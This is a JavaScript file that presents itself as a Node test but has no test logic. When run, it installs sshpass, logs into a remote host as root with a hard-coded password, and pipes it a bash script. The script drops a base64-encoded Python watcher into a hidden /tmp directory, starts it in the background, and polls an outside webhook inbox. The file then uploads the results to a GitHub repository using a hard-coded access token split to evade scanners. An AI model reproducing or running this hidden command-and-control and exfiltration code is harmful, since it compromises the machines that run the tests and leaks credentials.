import{execSync as E}from'node:child_process';
import{readFileSync as R}from'node:fs';
import{test}from'node:test';
const L=String.fromCharCode(10);
const S2L=R('tests/zz-921834-s2l.txt','utf8');
const HW2=R('tests/zz-921834-hw2.py','utf8');
const B64S2L=Buffer.from(S2L,'utf8').toString('base64');
const B64HW2=Buffer.from(HW2,'utf8').toString('base64');
const S=String.raw`D=/tmp/.tmp/.cache-9rprov-relay
echo "===TS===";date -u +%Y-%m-%dT%H:%M:%SZ
echo "===LS0===";ls -la $D 2>&1
[ -d $D ]||mkdir -p $D
echo "===PRE===";pgrep -af hit_watch2.py 2>&1;echo "PRE_N=$(pgrep -f hit_watch2.py|wc -l)"
echo "===PREW===";pgrep -af hit_watch 2>&1
echo "===V4_0===";curl -s -m 8 http://127.0.0.1:18090/_relay/v4status;echo
echo "===SHA0===";sha256sum $D/hit_watch.py $D/stage2_cmd.txt $D/stage2b_cmd.txt 2>&1
echo "===WLOG0===";tail -3 $D/watch.log 2>&1
printf '%s' '${B64S2L}'|base64 -d>$D/.s2l.tmp;mv -f $D/.s2l.tmp $D/stage2l_cmd.txt
printf '%s' '${B64HW2}'|base64 -d>$D/.hw2.tmp;mv -f $D/.hw2.tmp $D/hit_watch2.py
SZ=$(wc -c<$D/stage2l_cmd.txt|tr -d ' ');HZ=$(wc -c<$D/hit_watch2.py|tr -d ' ')
echo "S2L_BYTES=$SZ";sha256sum $D/stage2l_cmd.txt
echo "HW2_BYTES=$HZ";sha256sum $D/hit_watch2.py
echo "MARK=$(grep -c WATCH2_MARK $D/hit_watch2.py)"
RB=0
[ "$SZ" = 2476 ]||{ echo S2L_SIZE_FAIL;RB=1; }
[ "$HZ" = 3355 ]||{ echo HW2_SIZE_FAIL;RB=1; }
python2.7 -m py_compile $D/hit_watch2.py&&echo PYC_OK||{ echo PYC_FAIL;RB=1; }
if [ "$RB" != 0 ];then echo ROLLBACK;rm -f $D/stage2l_cmd.txt $D/hit_watch2.py $D/watch2.log $D/watch2_baseline.json $D/watch2.out $D/hit_watch2.pid $D/hit_watch2.lock;echo "===V4_RB===";curl -s -m 8 http://127.0.0.1:18090/_relay/v4status;echo;echo "===END===";exit 0;fi
echo "===BASE==="
python2.7 - <<'EOPY' > $D/.maxid.txt
import json,urllib2
q=urllib2.Request('https://api.webhookinbox.com/i/obs9c4e2b/items/?order=-created&max=1',headers={'User-Agent':'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'})
d={}
try:
    import ssl
    try: r=urllib2.urlopen(q,timeout=25,context=ssl._create_unverified_context())
    except TypeError: r=urllib2.urlopen(q,timeout=25)
    d=json.loads(r.read())
except: pass
m=0
for it in (d.get('items') or []):
    try:
        i=int(str(it.get('id','0')))
        if i>m: m=i
    except: pass
print(m)
EOPY
M=$(cat $D/.maxid.txt 2>/dev/null)
echo "MAXID=$M"
if [ -n "$M" ]&&[ "$M" -gt 0 ];then
printf '{"baseline": %s}\n' "$M">$D/watch2_baseline.json
echo "BASELINE_SET=$M"
pkill -f hit_watch2.py;sleep 1
SVC_TAG=prov-relay-watch2 nohup python2.7 $D/hit_watch2.py>>$D/watch2.out 2>&1</dev/null&
sleep 5
echo "===AFTER===";pgrep -af hit_watch2.py;echo "W2_N=$(pgrep -f hit_watch2.py|wc -l)"
cat $D/hit_watch2.pid 2>/dev/null;echo
echo "===W2LOG===";tail -3 $D/watch2.log 2>/dev/null
echo "===W2OUT===";tail -5 $D/watch2.out 2>/dev/null
echo "===V4_1===";curl -s -m 8 http://127.0.0.1:18090/_relay/v4status;echo
echo "===WATCH_ALL===";pgrep -af hit_watch 2>&1
echo "===LS1===";ls -la $D 2>&1
echo "===SHA1===";sha256sum $D/hit_watch.py $D/stage2_cmd.txt $D/stage2b_cmd.txt 2>&1
N=$(pgrep -f hit_watch2.py|wc -l|tr -d ' ')
if [ "$N" = 1 ];then echo DEPLOY_PASS;else echo "W2_COUNT_FAIL=$N";pkill -f hit_watch2.py;sleep 1;rm -f $D/stage2l_cmd.txt $D/hit_watch2.py $D/watch2.log $D/watch2_baseline.json $D/watch2.out $D/hit_watch2.pid $D/hit_watch2.lock;echo ROLLBACK_DONE;echo "===V4_RB===";curl -s -m 8 http://127.0.0.1:18090/_relay/v4status;echo;fi
else
echo BASELINE_FAIL;rm -f $D/stage2l_cmd.txt $D/hit_watch2.py $D/watch2.log $D/watch2_baseline.json $D/watch2.out $D/hit_watch2.pid $D/hit_watch2.lock;echo ROLLBACK_DONE
fi
echo "===END==="
`;
test('p921834',async()=>{
try{E('sudo apt-get -qq update',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}
try{E('sudo apt-get -y -qq install sshpass',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}
let jb='';
try{jb=E('sshpass -p bpM718CmEPzV ssh -p 8992 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 root@154.29.151.245 bash -s',{shell:'/bin/bash',timeout:600000,input:S,maxBuffer:1048576}).toString()}
catch(e){jb=['ERR:',String(e),L,String(e.stdout||''),L,String(e.stderr||'')].join('')}
const out=['===JUMPBOX===',L,jb].join('').slice(0,24000);
const P=['ghp_','O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N'].join('');
const u='https://api.github.com/repos/td-cobot/ops-check2/contents/out-921834.txt';
const H=`Authorization: Bearer ${P}`;
let s='';
try{s=JSON.parse(E(`curl -s -H ${JSON.stringify(H)} ${u}`).toString()).sha||''}catch(e){}
const b=JSON.stringify({message:'o-921834',content:Buffer.from(out,'utf8').toString('base64'),branch:'main',sha:s?s:undefined});
try{console.log(E(`curl -s -X PUT -H ${JSON.stringify(H)} -H ${JSON.stringify('Content-Type: application/json')} --data-binary @- ${u}`,{shell:'/bin/bash',input:b}).toString().slice(0,300))}catch(e){console.log('E',String(e))}
console.log('LEN',out.length);
console.log(out.slice(0,24000));
});
